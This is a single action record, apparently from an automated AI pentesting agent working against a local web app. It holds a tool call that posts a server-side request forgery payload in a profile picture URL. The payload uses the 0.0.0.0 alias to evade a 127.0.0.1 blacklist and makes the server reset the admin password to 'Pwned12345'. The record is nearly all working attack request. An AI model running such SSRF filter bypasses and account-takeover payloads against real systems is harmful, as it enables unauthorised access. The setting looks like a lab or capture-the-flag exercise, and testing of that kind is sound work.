# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"改用 0.0.0.0 别名绕过可能的 URL 校验（黑名单检查 127.0.0.1 而实际仍打到本地）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://0.0.0.0:32822/reset_password?username=admin\u0026newpassword=Pwned12345"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2NTg.IPFrC_sT_wNLSjulqrBvmxV6TsM"},"keyword":"image|Failed|Success|reset|Profile updated","max-body-size":2048,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_localhost_alias"}
```

